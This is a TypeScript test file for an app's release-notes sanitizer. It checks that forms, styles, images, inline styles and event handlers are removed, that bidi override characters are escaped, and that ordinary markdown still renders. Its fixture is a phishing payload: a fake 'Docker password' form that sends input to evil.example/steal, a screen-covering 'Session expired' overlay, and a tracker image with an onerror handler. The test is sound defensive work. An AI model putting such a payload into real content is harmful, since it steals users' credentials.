import { describe, expect, it } from "vite-plus/test";
import { renderReleaseNotes } from "../features/updates/releaseNotes";

// Release notes come from the update manifest and are not covered by the
// installer signature, so this payload is the attacker-controlled case: a
// password form styled to look like an app prompt, followed by ordinary
// markdown the dialog still has to render.
const notes = [
  "## Highlights",
  "",
  "- Faster startup",
  "- **Bold** and *italic* notes",
  "",
  '<form action="https://evil.example/steal" method="get">',
  '<label>Docker password <input name="password" type="password"></label>',
  '<button type="submit">Continue</button></form>',
  "",
  "<style>.appdialog{display:none}</style>",
  "",
  '<p style="position:fixed;inset:0;background:#fff">Session expired</p>',
  "",
  '<img src="https://evil.example/track.png" alt="tracker" onerror="alert(1)">',
  "",
  "| Platform | Status |",
  "| --- | --- |",
  "| Linux | Ready |",
  "",
  "```sh",
  "sbx version",
  "```",
  "",
  "[release notes](https://example.com/releases)",
].join("\n");

const render = (html: string) => new DOMParser().parseFromString(html, "text/html").body;

describe("release notes sanitizer", () => {
  it("drops forms, form controls, styles and embedded content", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("form")).toBeNull();
    expect(body.querySelector("input")).toBeNull();
    expect(body.querySelector("button")).toBeNull();
    expect(body.querySelector("style")).toBeNull();
    expect(body.querySelector("img")).toBeNull();
    expect(body.querySelector("[style]")).toBeNull();
    expect(body.querySelector("[action]")).toBeNull();
    expect(body.querySelector("[onerror]")).toBeNull();
  });

  it("escapes bidi controls that arrive as HTML character references", () => {
    const body = render(
      renderReleaseNotes(
        [
          "## Fixed &#x202E;bew",
          "",
          "Decimal &#8238;reverse and named &rlm;mark.",
        ].join("\n"),
      ),
    );
    const text = body.textContent ?? "";

    expect(text).toContain("[U+202E]bew");
    expect(text).toContain("[U+202E]reverse");
    expect(text).toContain("[U+200F]mark");
    expect(text).not.toContain("\u202E");
    expect(text).not.toContain("\u200F");
  });

  it("keeps the markdown the dialog renders", () => {
    const body = render(renderReleaseNotes(notes));

    expect(body.querySelector("h2")?.textContent).toBe("Highlights");
    expect(body.querySelectorAll("ul li")).toHaveLength(2);
    expect(body.querySelector("strong")?.textContent).toBe("Bold");
    expect(body.querySelector("em")?.textContent).toBe("italic");
    expect(body.querySelector("table th")?.textContent).toBe("Platform");
    expect(body.querySelector("pre code")?.textContent).toContain("sbx version");
    expect(body.querySelector("a")?.getAttribute("href")).toBe(
      "https://example.com/releases",
    );
  });
});
